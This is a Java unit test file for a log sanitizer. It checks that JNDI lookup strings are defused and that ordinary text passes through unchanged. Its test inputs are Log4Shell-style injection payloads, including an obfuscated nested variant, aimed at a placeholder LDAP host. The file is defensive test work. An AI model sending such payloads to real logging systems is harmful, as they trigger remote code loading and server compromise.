package dvl4wa;

import org.junit.jupiter.api.Test;
import static org.junit.jupiter.api.Assertions.assertEquals;

public class LogSanitizerTest {

  @Test
  void neutralizesBasicJndiLookup() {
    assertEquals("$_{jndi:ldap://evil/a}", LogSanitizer.sanitize("${jndi:ldap://evil/a}"));
  }

  @Test
  void neutralizesNestedObfuscatedLookup() {
    assertEquals("$_{$_{lower:j}ndi:ldap://evil/a}",
        LogSanitizer.sanitize("${${lower:j}ndi:ldap://evil/a}"));
  }

  @Test
  void neutralizesMultipleLookupsInOneString() {
    assertEquals("prefix $_{jndi:ldap://a} mid $_{jndi:rmi://b} suffix",
        LogSanitizer.sanitize("prefix ${jndi:ldap://a} mid ${jndi:rmi://b} suffix"));
  }

  @Test
  void leavesPlainTextUnchanged() {
    assertEquals("hello world", LogSanitizer.sanitize("hello world"));
  }

  @Test
  void leavesStandaloneSpecialCharactersUnchanged() {
    assertEquals("cost: $5, config: {a:1}, tag: #done",
        LogSanitizer.sanitize("cost: $5, config: {a:1}, tag: #done"));
  }

  @Test
  void leavesEmptyStringUnchanged() {
    assertEquals("", LogSanitizer.sanitize(""));
  }
}
